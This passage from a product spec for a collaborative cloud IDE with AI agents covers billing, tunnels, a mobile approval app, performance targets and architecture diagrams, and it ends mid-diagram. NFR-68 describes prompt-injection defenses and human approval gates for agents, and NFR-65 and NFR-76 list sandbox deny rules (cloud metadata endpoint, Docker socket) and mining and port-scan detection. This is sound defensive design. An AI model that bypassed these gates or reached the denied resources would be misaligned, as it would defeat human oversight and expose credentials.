  - `/learn` — Persist a correction, convention, or complex setup into project Rules/Skills/KIs
  - `/context`, `/cost`, `/permissions`, `/skills`, `/hooks`, `/mcp`, `/plugins`, `/tasks`, `/add-dir`, `/codesearch`, `/diff`, `/clear` / `/new`.

### 3. Acceptance Criteria
* [ ] **AC-88.1:** Running `/learn` after correcting a project-specific build quirk writes a clean rule/KI entry; starting a brand-new conversation automatically surfaces that insight without repeating the mistake.
* [ ] **AC-88.2:** Typing `/` displays all registered built-in commands, workspace skills, and custom `.agents/commands/` / `.claude/commands/` Markdown slash commands with instant keyboard navigation.

---

```
================================================================================
FR-89: Zero-Setup Managed AI Credits, Model Routing & Seamless BYOK Overflow
================================================================================
```

### 1. User Story
*As a professional developer signing up for CollabIDE Cloud, I want Tab Autocomplete, Antigravity Agent Mode, and Claude/Gemini models to work immediately out of the box using included tier credits — with the freedom to overflow seamlessly to my own BYOK keys or local Ollama whenever I choose.*

### 2. Granular Functional Breakdown
* **FR-89.1 (One-Click Credit Source Selector):** Settings toggle allowing per-workspace choice between: `Managed Credits (Auto-Fallback to BYOK)`, `Managed Credits Only (Hard Stop at Cap)`, `BYOK Only (Ghost-Key Vault)`, and `Local Workstation Model (Ollama/vLLM via Tunnel)`.
* **FR-89.2 (Real-Time Cost & Token Attribution Widget):** Status bar & `/cost` popover displaying session token count (input, output, cache-read savings), estimated USD / credit burn, remaining monthly tier balance, and breakdown by model/subagent.
* **FR-89.3 (Team Pooled Budget Governance):** Organization admins configure monthly team credit pools, per-developer soft warning thresholds (80%), hard spend caps, and approved model allowlists (e.g., restrict Enterprise repos to ZDR-verified models only).

### 3. Acceptance Criteria
* [ ] **AC-89.1:** A newly registered Pro user opens a workspace and invokes Sidebar Agent + Tab Autocomplete in < 10 seconds without pasting a single external API key.
* [ ] **AC-89.2:** Live `/cost` meter reconciles to within 0.1% of the double-entry credit ledger (`SDR-15`).

---

```
================================================================================
FR-90: Local Workstation Companion Tunnel UI & Hybrid Cloud/Local Switcher
================================================================================
```

### 1. User Story
*As a developer who owns a powerful laptop or GPU desktop, I want to pair my local machine to CollabIDE's browser IDE via `collabide-tunnel` so I can run my local `claude` CLI, `agy` CLI, Docker stack, and private repos from any browser while collaborating live with teammates.*

### 2. Granular Functional Breakdown
* **FR-90.1 (Guided Device Pairing & Tunnel Manager):** Dashboard "Connect Local Machine" wizard generating a 1-line install/pair command (`npx collabide-tunnel login --dir .`), displaying connected online/offline machines, hardware specs (CPU/RAM/GPU), allowed directories, and 1-click remote revoke.
* **FR-90.2 (Seamless Cloud <-> Local Workspace Switching):** Workspaces clearly display a compute badge (`Cloud Firecracker VM` vs. `Local Tunnel: MacBook-Pro`), sharing identical Monaco, Yjs, Terminal, Git, LSP, Mission Control, and SFU Huddle UX.

### 3. Acceptance Criteria
* [ ] **AC-90.1:** Pairing a local workstation via Device Code OAuth exposes the chosen local directory in the browser IDE within 10s; revoking the device from the Dashboard immediately terminates the mTLS tunnel within < 1s.

---

```
================================================================================
FR-91: Multi-Tier Subscription Management, Live Quota Dashboard & Billing Portal
================================================================================
```

### 1. User Story
*As an individual developer or engineering manager, I want clear visibility into my plan tier (Free / Pro / Team / Enterprise), real-time cloud VM compute hours, storage usage, AI credits, and team seats, with self-serve upgrades, downgrades, and spending caps.*

### 2. Granular Functional Breakdown
* **FR-91.1 (Live Usage & Entitlement Dashboard):** Real-time meters for Compute Hours (vCPU-hrs), Storage GB, Managed AI Credits, Active Warm Sandboxes, and Team Seats, updated within 60 seconds of consumption.
* **FR-91.2 (Self-Serve Tier Transitions & Graceful Downgrades):** Instant plan upgrades via Stripe Checkout/Customer Portal propagate updated ticket entitlements within < 5 seconds (next ticket refresh). Downgrading from Pro -> Free preserves all user repositories and snapshots in read-only/exportable object storage for 30 days (zero sudden data deletion!).
* **FR-91.3 (Community Self-Hosted Bypass):** When deployed under `BILLING_MODE=self_hosted` (Profile A FYP / self-hosted teams), all SaaS paywalls and Stripe UI surfaces hide cleanly, presenting local server hardware resource monitors instead.

### 3. Acceptance Criteria
* [ ] **AC-91.1:** Upgrading a Free account to Pro via webhook immediately unlocks Firecracker MicroVM warm pool scheduling (`pro-warm-pool`) and increases `/swarm` worker limit on the very next session ticket.

---

```
================================================================================
FR-92: Responsive Mobile & Tablet Mission Control Companion (On-the-Go PWA & Push)
================================================================================
```

### 1. User Story
*As a developer away from my home desktop computer, I want a fast, touch-optimized Mobile Mission Control & Inbox web companion (installable as an online PWA) so I can wake cloud VMs, prompt agents (`Native Core`, `claude`, `agy`), review & comment on Implementation Plans, tap `Proceed` or `Approve/Deny` on tool calls, inspect code diffs & terminal output, and handle mobile Browser login handoffs directly from my phone.*

### 2. Granular Functional Breakdown
* **FR-92.1 (Responsive Scope Separation — Mobile Shell vs. Desktop Workbench):**
  - Full split-grid Monaco IDE workbench remains tailored to desktop & tablet landscape (`≥ 1024px` / `1280×720`, `NFR-55`).
  - Mobile & portrait-tablet viewports (`360px – 1023px`) automatically mount a dedicated, touch-first **Mobile Mission Control Shell** (minimum 44×44px WCAG touch targets, iOS/Android safe-area insets) with 4 bottom navigation tabs:
    1. **Inbox:** Action-required queue with 1-tap `Approve / Deny` tool permission cards, Implementation Plan `Proceed` gates, `ask_question` multiple-choice pickers, Browser login/CAPTCHA handoff alerts, and completed `/goal` / `/swarm` summaries.
    2. **Chat:** Full streaming Agent Chat Canvas with bottom-sheet `@`-mention & `/` slash command pickers, **voice-to-text prompt dictation**, mobile camera/photo screenshot attachment, live Focus Pill, and collapsible Live Steps checklist.
    3. **Review:** Touch-friendly Artifact reader (GFM Markdown, pinch-zoom Mermaid diagrams, KaTeX math, WebM recordings) with tap-to-comment inline feedback, vertical unified **Files Changed** diff viewer (Accept/Reject per file or hunk), quick read-only file inspector, and live auto-scrolling Terminal / Background Task log tail.
    4. **Workspaces:** Switch repositories, wake/hibernate Cloud VMs with real-time boot status, manage paired `collabide-tunnel` workstations, and check live `/cost` & tier quotas.
* **FR-92.2 (Online PWA Shell & VAPID Web Push Notifications):**
  - Serves `manifest.json` + Push Service Worker (supporting Android Chrome & iOS Safari 16.4+ "Add to Home Screen") strictly for fast app-shell launch and **lock-screen Web Push alerts** (does not attempt offline local compilation).
  - Control Plane dispatches encrypted VAPID Web Push alerts whenever an unattended background Cloud VM agent pauses for human input/approval, finishes a long task, hits an error, or approaches a spend threshold; tapping the notification deep-links directly to that exact conversation and approval card.
* **FR-92.3 (Touch-Interactive Agent Browser Handoff):**
  - Streams the Chromium CDP Browser Subagent canvas (`FR-75`) adaptively to mobile screens with touch tap, drag-scroll, pinch-zoom, and native mobile keyboard dispatch so users can complete 2FA or OAuth logins from their phone and hand control straight back to the agent.
* **FR-92.4 (Biometric / WebAuthn High-Risk Approval Gate):**
  - Optional FaceID / TouchID / Android Biometric (`WebAuthn` user-verification) check before approving destructive shell commands, production deploy hooks, or `always-proceed` switches from a mobile device.

### 3. Acceptance Criteria
* [ ] **AC-92.1:** Opening CollabIDE on a 390×844 mobile viewport loads the Mobile Mission Control shell without downloading Monaco Editor or Tree-sitter WASM chunks, achieving interactive render in **< 1.5s** on 4G.
* [ ] **AC-92.2:** Starting a cloud agent task from a phone, locking the phone screen, and waiting for a `PreToolUse` approval triggers a lock-screen Web Push notification within **< 5 seconds**; tapping it opens the exact approval card where 1-tap `Approve` resumes the cloud VM agent immediately.
* [ ] **AC-92.3:** Switching apps for 5 minutes on cellular network and returning resynchronizes missed agent events smoothly via `lastSeenEventId` delta catch-up without losing scroll position or duplicating chat messages.

---

## 8. Granular Non-Functional Requirements & Engineering SLAs (NFR-56 – NFR-77)

```
================================================================================
NFR-56: Virtualized & Lazy-Loaded Monorepo File Tree
================================================================================
```
* **Problem:** Loading a 100,000-file monorepo (e.g., Chromium / Linux kernel) into React DOM freezes the main thread and consumes > 800MB browser RAM.
* **Specifications:**
  - **NFR-56.1 (Shallow Lazy RPC):** Filesystem API returns only immediate children (`GET /api/fs/tree?path=/src&depth=1` or Channel `0x0A`); subtrees load on folder expansion and cache with `inotify` invalidation.
  - **NFR-56.2 (DOM Windowing):** Explorer renders via `@tanstack/react-virtual` (or `react-window`) over a flattened visible-node array.
  - **NFR-56.3 (Hard DOM Node Cap):** Rendered Explorer DOM nodes **MUST NOT exceed 100 elements** regardless of repository size (100 or 100,000+ files).
* **Acceptance Criteria:**
  - [ ] **AC-56.1:** Opening a 50,000-file repository displays the root tree in **< 150ms**.
  - [ ] **AC-56.2:** File Explorer heap usage stays **< 40MB** and scrolling sustains **60 FPS**.

---

```
================================================================================
NFR-57: Piece Tree Large-File Editing & WebGL2 Rendering Performance
================================================================================
```
* **Problem:** Array-of-lines editors crash or pause on 50MB+ logs, generated GraphQL schemas, or minified bundles; DOM-based terminal renderers drop below 15 FPS under rapid `npm install` or `claude` streaming output.
* **Specifications:**
  - **NFR-57.1 (Piece Tree Buffer — VS Code Core):** Monaco's Red-Black Piece Tree buffer maintains $O(\log N)$ insertion/deletion complexity and low memory amplification on files up to **100MB** (with automatic graceful degradation: disable Tree-sitter/LSP/CRDT mirroring above configurable `5MB` threshold, offering fast read-only/local viewer).
  - **NFR-57.2 (WebGL2 Terminal & Canvas Acceleration):** `xterm.js` runs with `@xterm/addon-webgl` (automatic fallback to Canvas/DOM if WebGL context lost) targeting a **< 16.6ms frame budget (60 FPS)** during 10MB/s burst stdout streams.
  - **NFR-57.3 (Off-Main-Thread Parsing & Diffing):** Tree-sitter WASM parsing, TextMate tokenization, Myers diff calculation, and SFrame encryption run strictly inside dedicated Browser Web Workers so typing latency (`INP`) stays **< 16ms P95**.
* **Acceptance Criteria:**
  - [ ] **AC-57.1:** Opening a 50MB JSON/log file in Monaco completes in **< 400ms** with smooth 60 FPS scrolling.
  - [ ] **AC-57.2:** Streaming 50,000 lines of ANSI output in xterm.js maintains ≥ 55 FPS without dropping editor typing responsiveness.

---

```
================================================================================
NFR-58: Native Binary Yjs Protocol, Zero-Deflate Hot Path & 3-Tier Backpressure
================================================================================
```
* **Problem:** JSON serialization and WebSocket `perMessageDeflate` (zlib) saturate server CPUs at ~15,000 users; unthrottled cursor frames from 100k users swamp slow links and cause OOM server buffer bloat.
* **Specifications:**
  - **NFR-58.1 (Pure Binary Wire Format):** CRDT updates transmit exclusively as Yjs native `Uint8Array` over WebSocket binary frames (`opcode 0x2`) prefixed with a 1-byte channel header (`Section 9.4`). JSON serialization on the typing hot path is strictly forbidden.
  - **NFR-58.2 (Zero Per-Message Deflate on Hot Path):** `perMessageDeflate: false` on Realtime WebSocket servers, eliminating ~75–80% of CPU overhead and ~300KB/socket zlib window RAM (saving ~30GB RAM across 100k sockets!). Large cold initial snapshots (> 64KB) are pre-compressed once with `zstd` at storage time and served as compressed blobs.
  - **NFR-58.3 (3-Tier Priority Traffic Classification & Shedding):**
    - **Class 1 — Guaranteed Reliable (Never Dropped):** Yjs CRDT deltas (`0x01`), Role/Governance (`0x09`), Chat messages & ACKs (`0x03`).
    - **Class 2 — Coalesced / Flow-Controlled:** Agent streaming token deltas (`0x07`), PTY chunks (`0x04`). Flow-controlled via window credits if client lags.
    - **Class 3 — Transient / Droppable:** Live cursors, selections, typing indicators (`0x02`). Capped at 10–15 Hz (`SDR-09`).
  - **NFR-58.4 (Socket Backpressure Guard):** Before writing any Class 3 frame, the server checks `ws.bufferedAmount`. If `ws.bufferedAmount > 65536` (64KB), Class 3 frames are **dropped immediately**; if `ws.bufferedAmount > 2097152` (2MB) continuously for 10s, the slow zombie socket is cleanly terminated (`4408 Slow Consumer`) to protect pod RSS.
* **Acceptance Criteria:**
  - [ ] **AC-58.1:** DevTools frame capture confirms 100% binary `Uint8Array` frames (`perMessageDeflate: false`) on typing sync.
  - [ ] **AC-58.2:** Throttling a client to 64 Kbps drops Class 3 cursor updates cleanly while delivering 100% of Class 1 keystrokes with zero server RSS growth.

---

```
================================================================================
NFR-59: Two-Tier Sync State, Request Coalescing & Debounced Snapshot Flusher
================================================================================
```
* **Problem:** Writing every keystroke directly to MongoDB destroys IOPS; keeping state solely in RAM risks total data loss on pod crash; cold room joins trigger read stampedes.
* **Specifications:**
  - **NFR-59.1 (Tier 1 — Hot Owner RAM):** Active Yjs `WSSharedDoc` serves all edits from Owner Pod RAM at microsecond latency; evicted 60s after `conns.size === 0`.
  - **NFR-59.2 (Tier 2 — Append-Only Delta Log + 10s Batch Flush):** Binary updates accumulate in an in-memory buffer and flush every **10 seconds** via batched `BulkWrite` (MongoDB) / async batch (ScyllaDB).
  - **NFR-59.3 (Automatic Snapshot Compaction):** Every **50 flushed deltas** or **5 minutes** of activity, compact via `Y.encodeStateAsUpdate(doc)` (zstd-compressed) to base snapshot storage (MongoDB/S3) and trim old deltas.
  - **NFR-59.4 (Singleflight Cold Load — `SDR-08.3`):** Cold room loads wrap snapshot + tail delta hydration in `RequestCoalescer` so $N$ simultaneous joiners trigger exactly **1** DB read.
  - **NFR-59.5 (Zero-Loss Graceful Shutdown):** Hook `SIGTERM`/`SIGINT` (`preStop` + 20s Kubernetes `terminationGracePeriodSeconds`) to flush all dirty room buffers synchronously before process exit.
* **Acceptance Criteria:**
  - [ ] **AC-59.1:** 60 seconds of continuous typing by 10 users produces **≤ 6** batched DB writes.
  - [ ] **AC-59.2:** Sending `SIGTERM` to an active Realtime pod loses **0 committed keystrokes** upon client failover.

---

```
================================================================================
NFR-60: Linux Kernel C100K Parameter Tuning, Socket Budgets & Pod Quotas
================================================================================
```
* **Problem:** Default Linux kernel settings (`ulimit -n 1024`, `somaxconn=128`, 64KB+ default TCP buffers) hit `EMFILE`, SYN drops, and > 10GB kernel memory exhaustion well before 100k concurrent sockets.
* **Specifications:**
  - **NFR-60.1 (Systemd & Kernel FD Limits):**
    ```ini
    # /etc/security/limits.conf & /etc/sysctl.d/99-collabide-c100k.conf
    * soft nofile 1048576
    * hard nofile 1048576
    fs.file-max = 2097152
    fs.nr_open = 2097152
    fs.inotify.max_user_watches = 524288
    fs.inotify.max_user_instances = 8192
    ```
  - **NFR-60.2 (TCP Backlog, Fast Reuse & Tight Memory Buffers):**
    ```ini
    net.core.somaxconn = 65535
    net.ipv4.tcp_max_syn_backlog = 65535
    net.core.netdev_max_backlog = 65535
    net.ipv4.tcp_tw_reuse = 1
    net.ipv4.tcp_fin_timeout = 15
    net.ipv4.ip_local_port_range = 1024 65535
    net.ipv4.tcp_rmem = 4096 16384 131072
    net.ipv4.tcp_wmem = 4096 16384 131072
    net.ipv4.tcp_keepalive_time = 60
    net.ipv4.tcp_keepalive_intvl = 15
    net.ipv4.tcp_keepalive_probes = 4
    net.netfilter.nf_conntrack_max = 1048576
    ```
  - **NFR-60.3 (Pod Density & cgroup Budgets):**
    - Realtime Pod: `requests: { cpu: "500m", memory: "512Mi" }`, `limits: { cpu: "1000m", memory: "1Gi" }`, `NODE_OPTIONS="--max-old-space-size=768"`.
    - Target density: **2,500 active WebSocket connections/pod** (< 180KB RSS/socket -> < 450MB RSS/pod). **40 Realtime Pods = 100,000 concurrent users**.
* **Acceptance Criteria:**
  - [ ] **AC-60.1:** Single Realtime pod sustains 2,500 active stateful WebSockets at **< 450MB RSS** and **< 50ms P99 event-loop lag**.
  - [ ] **AC-60.2:** Single EKS worker node sustains 25,000+ concurrent TCP sockets with **0 `dmesg` conntrack/SYN drop warnings**.

---

```
================================================================================
NFR-61: Reconnect Storm Resiliency, Decorrelated Jitter & Delta Resynchronization
================================================================================
```
* **Specifications:**
  - **NFR-61.1 (Decorrelated Exponential Jitter):** Reconnecting clients sleep:
    $$t_{\text{sleep}} = \min\left(t_{\max},\ \text{random}\left(t_{\text{base}},\ t_{\text{prev}} \times 3\right)\right), \quad t_{\text{base}} = 1\text{s},\ t_{\max} = 30\text{s}$$
  - **NFR-61.2 (Yjs State-Vector & Snowflake Cursor Delta Catch-Up):** Reconnecting clients transmit ONLY their compact `Y.encodeStateVector(doc)` (~30–200 bytes) + `lastSeenChatSnowflake` + `lastSeenAgentEventId`; servers reply with ONLY missing diffs (`SyncStep2` + unread chat delta + missed agent events).
  - **NFR-61.3 (PreStop Staged Drainage):** On `SIGTERM`, pods broadcast `system:pod_draining { drainWindowMs: 12000 }`; clients pick a uniform random delay in `[0, 12000ms]` to re-ticket and reconnect smoothly before hard socket close.
* **Acceptance Criteria:**
  - [ ] **AC-61.1:** Killing a pod holding 2,500 users spreads reconnects evenly across 12–15s with **0 failed ticket requests** and **< 2KB** resync payload per 5-second disconnect.

---

```
================================================================================
NFR-62: Distributed 100k k6 Load Generator, Chaos Suite & Observability Pipeline
================================================================================
```
* **Specifications:**
  - **NFR-62.1 (Multi-IP Distributed Load Fleet):** 10–12 AWS Spot EC2 / Kubernetes Job workers running `k6` (or Go/Rust WebSocket load runner), each holding 10,000 virtual users across secondary ENI/IPs (overcoming the 65,535 16-bit ephemeral port cap per source IP!). Each VU performs RS256 ticket fetch, WSS connect, Yjs state-vector handshake, realistic 20–40 WPM binary edits, 10 Hz cursor ticks, periodic chat sends, and ping responses.
  - **NFR-62.2 (Prometheus Metrics & Grafana Dashboards):** Expose `/metrics` (`prom-client`) tracking `collab_active_websocket_connections`, `collab_active_rooms`, `collab_sync_roundtrip_latency_ms` (histogram), `nodejs_eventloop_lag_p99_seconds`, `collab_coalesced_requests_total`, `collab_cursor_drops_total`, `collab_sandbox_boot_ms`, `collab_llm_proxy_ttft_ms`, `collab_sfu_packet_loss_ratio`, and Envoy/Redis/MongoDB saturation.
  - **NFR-62.3 (Chaos Engineering Validation):** Automated chaos scenarios killing 25% of Realtime pods, injecting 200ms network jitter, simulating a 10s Redis failover, and simulating AWS Spot interruption notices while asserting zero data loss and full CRDT convergence.
* **Acceptance Criteria:**
  - [ ] **AC-62.1:** Sustain **100,000 concurrent stateful WebSocket connections for ≥ 30 continuous minutes** with **P99 CRDT round-trip latency < 50ms** and **P99 event-loop lag < 50ms** across all 40 pods.
  - [ ] **AC-62.2:** Complete 1-hour AWS EKS Spot benchmark executes for **< \$5.00 USD total cloud cost** (`NFR-73`).

---

```
================================================================================
NFR-63 through NFR-74: Media QoS, Sandbox Security, AI Latency, Crypto & Governance SLAs
================================================================================
```

* **NFR-63 (WebRTC SFU Media QoS — Meet/Discord Grade):**
  - End-to-end mouth-to-ear audio latency **< 150ms P95** (same region); Opus DTX + In-Band FEC maintains intelligible voice up to **15% packet loss**; Simulcast/SVC switches layers in **< 2s** under bandwidth drops; single SFU node supports **≥ 500 concurrent media subscribers** / **≥ 50 active speakers** without transcoding.
* **NFR-64 (Messaging Scale & Partition SLA — Discord/WhatsApp Grade):**
  - Chat fan-out P99 latency **< 30ms** within room; history pagination P99 **< 15ms** even at 10M+ messages/room via 10-day bucket partitioning; 100% idempotent deduplication on `clientMsgId` retries; monotonic Snowflake ordering guaranteed.
* **NFR-65 (Multi-Tenant Compute & Sandbox Isolation Security):**
  - Profile A enforces gVisor (`runsc`) or strict seccomp-bpf + AppArmor + `--cap-drop=ALL` + non-root UID + inner `bwrap`; Profile B enforces **Firecracker KVM hardware virtualization** (dedicated guest kernel).
  - Hard cgroup v2 caps (CPU/RAM/PIDs/Disk/IO); zero access to `169.254.169.254`, host sockets, Docker daemon socket, or neighboring sandboxes; zero real API/Git secrets inside sandbox (`SDR-12`).
* **NFR-66 (Sandbox Boot SLA & Idle Auto-Hibernate Economics):**
  - Warm Pool claim latency **< 50ms** (Firecracker) / **< 300ms** (Docker); snapshot memory restore **< 250ms**; cold volume hydration **< 2s**; idle sandboxes auto-hibernate to S3/R2 after 15 minutes with zero active users/jobs, reducing idle compute cost to **\$0.00/hr**.
* **NFR-67 (AI Streaming Latency & Preemption Budgets):**
  - Antigravity Tab inline autocomplete **P95 TTFT < 180ms**; Sidebar Chat / CLI Agent **P95 TTFT < 500ms** (excluding provider queue spikes); token streaming frame pacing ≤ 33ms; clicking **Cancel/Stop** aborts upstream LLM stream in **< 100ms** and kills child command process groups in **< 500ms**.
* **NFR-68 (Prompt-Injection Defense-in-Depth & Safety Gates):**
  - Untrusted external inputs (web pages, cloned repos, MCP responses, terminal outputs) are explicitly tagged/delimited as untrusted data; destructive commands and unapproved domains require human confirmation (`FR-86`); Organization `PreToolUse` hooks and security gates ALWAYS **fail closed**; Ghost-Key Proxy guarantees zero key theft even under worst-case RCE; Browser Subagent strictly refuses CAPTCHA/anti-bot bypasses (`FR-75.3`).
* **NFR-69 (CRDT-to-POSIX Convergence Invariants — `SDR-06`):**
  - Concurrent human Monaco typing + external `claude`/`agy`/`git` disk writes MUST deterministically converge to byte-identical state across all clients and disk within **< 100ms**, with **0 clobbered concurrent non-overlapping human edits** and **0 echo-loop amplification** (verified by fuzzing 10,000 random concurrent edit interleavings).
* **NFR-70 (End-to-End Cryptography & Key Management Standards):**
  - Transport: **TLS 1.3** everywhere (external + internal mTLS between Control Plane, Envoy, Realtime Pods, and Sandbox Gateways).
  - Media: Mandatory **DTLS-SRTP** + optional Zero-Trust **SFrame (AES-GCM-128)** + **MLS (RFC 9420)** group key ratcheting ($O(\log N)$).
  - Chat: Optional Zero-Trust **Signal Sender Keys** ($O(1)$ group encryption).
  - Secrets at Rest: **AES-256-GCM** envelope encryption via AWS KMS (Profile B) / master KEK with key rotation (Profile A); passwords hashed with **Argon2id** (or bcrypt cost ≥ 12 per `FR-01` compatibility).
* **NFR-71 (End-to-End Distributed Tracing — OpenTelemetry W3C TraceContext):**
  - Propagate `traceparent` headers across Browser -> Envoy -> Control Plane -> Realtime Pod -> Sandbox Gateway -> `collab-agentd` -> Ghost-Key Proxy -> Upstream LLM, enabling single-pane latency flamegraphs and per-workspace token/cost attribution.
* **NFR-72 (Accessibility WCAG 2.1 AA, Cross-Origin Isolation & Browser Support):**
  - Full keyboard-only operability across Workbench, Command Palette, Mission Control, Artifacts, and Terminals; ARIA live regions for agent status/chat/terminal screen readers; `prefers-reduced-motion` compliance; `Cross-Origin-Opener-Policy: same-origin` & `Cross-Origin-Embedder-Policy: credentialless` headers where `SharedArrayBuffer` (WASM workers / AudioWorklets) is required; desktop Workbench verified on Chrome, Edge, Firefox, and Safari at ≥ 1280×720 (`NFR-54`, `NFR-55`); Mobile Mission Control Companion (`FR-92`) verified on iOS Safari 16.4+ and Android Chrome at 360px–1023px.
* **NFR-73 (Dual-Profile Resource & Cost Envelope):**
  - Profile A Core: **< 3.5GB RAM** on single VM; Profile A Full Agentic (LSP + Chromium + CLI): **< 7.2GB RAM** on single 8GB Hetzner CPX31.
  - Profile B 100k WebSocket Simulation (1 hour on AWS EKS Spot): **< \$5.00 USD** (detailed math in Section 10).
* **NFR-74 (Legal/ToS Compliance, Immutable Auditability & Right-to-Erasure):**
  - Strict enforcement against consumer OAuth subscription pooling (`Section 3.4`); append-only structured audit log recording every agent tool call, hook decision, permission grant, RBAC change, and Ghost-Key egress event (redacting code/secrets per `NFR-23`, `NFR-26`); complete cryptographic deletion/right-to-erasure across MongoDB, ScyllaDB, Redis, S3 snapshots, Transcripts, and Knowledge Items within 24 hours of workspace/account deletion.
* **NFR-75 (Multi-Tenant Compute Tier Isolation & Noisy-Neighbor SLA Protection — `SDR-17`):**
  - Free, Pro, Team, and Enterprise sandboxes MUST execute on strictly separated Kubernetes NodePools / KVM host groups; 100% saturation of the `free-burstable` pool MUST produce **< 1% P99 latency degradation** on Pro/Team/Enterprise workloads; Pro/Team Firecracker Warm Pool availability SLA ≥ **99.9%** with automatic horizontal node scaling via Karpenter.
* **NFR-76 (Financial Ledger ACID Consistency, Idempotent Metering & Anti-Abuse Controls):**
  - Double-entry credit ledger (`SDR-15`) MUST guarantee zero negative balances and 100% idempotency on retried usage/Stripe webhook events (`idempotencyKey` unique index).
  - **Free-Tier Anti-Abuse & Anti-Cryptomining Defense:** Mandatory email + GitHub/phone/risk-score verification before provisioning cloud Free-tier compute (Local Companion Tunnel remains frictionless); eBPF/cgroup telemetry automatically flags sustained >95% CPU + stratum/mining-pool DNS/TLS patterns or port-scanning bursts inside Free sandboxes, suspending abusive containers within 30 seconds and logging forensic evidence.
* **NFR-77 (Mobile Mission Control Performance, Push SLA & Cellular Resilience — `FR-92`):**
  - Route-level code splitting MUST keep the initial Mobile Mission Control JavaScript bundle **< 250KB gzipped** (strictly excluding Monaco Editor, LSP clients, and xterm WebGL chunks until/unless desktop workbench loads).
  - VAPID Web Push delivery latency from `collab-agentd` approval pause to client push gateway dispatch MUST be **< 5 seconds P95**.
  - Backgrounded mobile tabs resuming from iOS/Android OS suspension MUST silently refresh tickets and delta-sync missed `transcript.jsonl` / Snowflake chat events in **< 800ms** on 4G without forcing a full page reload.

---

## 9. End-to-End System Topology, Sequence Flows, Data Schemas & Wire Protocol

### 9.1 Master Full-Stack Distributed Topology (Profile A & Profile B)

```mermaid
flowchart TD
    subgraph ClientTier["1. Zero-Install Browser Client, Mobile PWA & Load Tier"]
        Browser["Desktop Workbench (Monaco Piece Tree + WebGL2 xterm + Yjs + Mission Control + SFrame Media) & Mobile Mission Control PWA (360px+, Web Push)"]
        K6["Distributed k6 / Rust Load Fleet (10-12 Spot Nodes, Multi-IP, 100k Virtual Users)"]
    end

    subgraph ControlPlane["2. Stateless Control Plane, Entitlements & Billing (REST / HTTPS)"]
        API["Control Plane API Fleet (Auth, RBAC, Tier Entitlements, Stripe Webhooks, Ticket Mint)"]
        MongoMeta["MongoDB Atlas / Ledger DB (Users, Workspaces, BYOK Vault, Double-Entry Credit Ledger, Audit)"]
    end

    subgraph IngressTier["3. Hyperscale L4/L7 Ingress & Routing"]
        NLB["AWS NLB (Layer 4 TCP Pass-Through: 443, 3478/5349)"]
        Envoy["Envoy Proxy Fleet (TLS 1.3, Consistent Ring-Hash on ?roomId, Rate Limit, Preview Proxy)"]
    end

    subgraph RealtimePlane["4. Real-Time Sync Data Plane (Hot Path - 40 Pods = 100k Users)"]
        Pod1["Realtime Pod 1 (Owner: Room A, C - 2,500 WSS)"]
        PodN["Realtime Pod N (Owner: Room B, D - 2,500 WSS, Singleflight Coalescer, 10s Flusher)"]
    end

    subgraph MediaPlane["5. Real-Time Media Plane (Meet / Discord Grade)"]
        SFU["Cascaded LiveKit / MediaSoup SFU (Simulcast/SVC, GCC, Dominant Speaker, SFrame/MLS)"]
        Coturn["Coturn STUN/TURN Cluster (UDP 3478 + TURN/TLS 443)"]
    end

    subgraph StateTier["6. Off-Hot-Path State, Messaging & Snapshots"]
        Redis["Sharded Redis / DragonflyDB (Global Presence, Read-States, Straggler Bridge, BullMQ)"]
        MsgStore["Bucketed Message & Delta Store (MongoDB / ScyllaDB: Snowflake IDs, 10-Day Buckets)"]
        ObjStore["S3 / R2 Object Store (Compacted Yjs Snapshots, MicroVM Images, Artifacts, Recordings)"]
    end

    subgraph ComputePlane["7. Off-Hot-Path Multi-Tier Compute & Hybrid Tunnel Plane"]
        SbxGw["Sandbox Gateway (Channels 0x04-0x0A Mux + Tier Pool Scheduler: Free / Pro / Team / BYOC)"]
        Sandbox["Tier-Isolated Cloud Sandbox (Free gVisor Docker OR Pro/Team Firecracker MicroVM)"]
        LocalTunnel["Local Workstation Companion Tunnel (collabide-tunnel: Zero-Cloud-VM Hybrid Compute)"]
        AgentD["collab-agentd (Native Core + claude CLI + agy CLI + Hooks + MCP + Subagents + Worktrees)"]
        VfsBridge["vfs-crdt-bridge (inotify + Minimal Myers Diff + Echo Suppression)"]
        LangTools["PTY Host + LSP Mux + DAP Mux + OpenVSX Remote ExtHost + Ripgrep"]
        BrowserPool["Sandboxed Chromium CDP Pool (Browser Subagent + Live Stream + WebM Recorder)"]
        GhostProxy["Ghost-Key Egress Proxy & Managed Commercial AI Gateway (Credit Ledger, Failover, ZDR, BYOK)"]
        ExtAPIs["Upstream External APIs (Anthropic/Bedrock, Gemini/Vertex, OpenAI, GitHub, Remote MCP)"]
    end

    subgraph ObsTier["8. Observability & Telemetry"]
        Otel["Prometheus + Grafana + OpenTelemetry Collector (Latency Heatmaps, Event-Loop Lag, Token Cost)"]
    end

    Browser -->|"1. HTTPS Auth & Tier Ticket Mint"| API
    API <--> MongoMeta
    Browser & K6 -->|"2. WSS /ws/v3?roomId=X (Channels 0x01-0x03, 0x09)"| NLB
    NLB --> Envoy
    Envoy -->|"Ring-Hash Affinity"| Pod1 & PodN
    Pod1 & PodN <-->|"Presence, Read-States & Stragglers Only"| Redis
    Pod1 & PodN -->|"10s Batched BulkWrite & Snowflake Chat"| MsgStore
    Pod1 & PodN -->|"Compacted Snapshots"| ObjStore

    Browser <-->|"WebRTC RTP/DTLS-SRTP + SFrame"| SFU
    Browser -.->|"NAT Fallback"| Coturn
    Coturn -.-> SFU

    Browser <-->|"3. WSS /sandbox/v3 (Channels 0x04-0x08, 0x0A)"| SbxGw
    SbxGw <--> Sandbox
    LocalTunnel -.->|"Outbound mTLS Reverse Tunnel"| SbxGw
    Sandbox --- AgentD
    Sandbox --- VfsBridge
    Sandbox --- LangTools
    VfsBridge <-->|"Internal mTLS Binary CRDT Sync"| Pod1
    AgentD <-->|"CDP Control & Screencast"| BrowserPool
    AgentD & LangTools -->|"Opaque Nonce Only (169.254.170.2:8443)"| GhostProxy
    GhostProxy -->|"Commercial API / BYOK / ZDR Headers (TLS 1.3)"| ExtAPIs

    Pod1 & PodN & Envoy & SFU & GhostProxy -.-> Otel
```

---

### 9.2 Sequence Flow 1: Concurrent Human Typing + `claude` / `agy` CLI File Edit + Ghost-Key Proxy

```mermaid
sequenceDiagram
    actor HumanA as Collaborator A (Monaco)
    actor HumanB as Collaborator B (Monaco)
    participant Pod as Owner Realtime Pod (Yjs RAM)
    participant Bridge as vfs-crdt-bridge (Sandbox)
    participant AgentD as collab-agentd (claude / agy CLI)
    participant Proxy as Ghost-Key Egress Proxy (Host)
    participant LLM as Anthropic / Google API

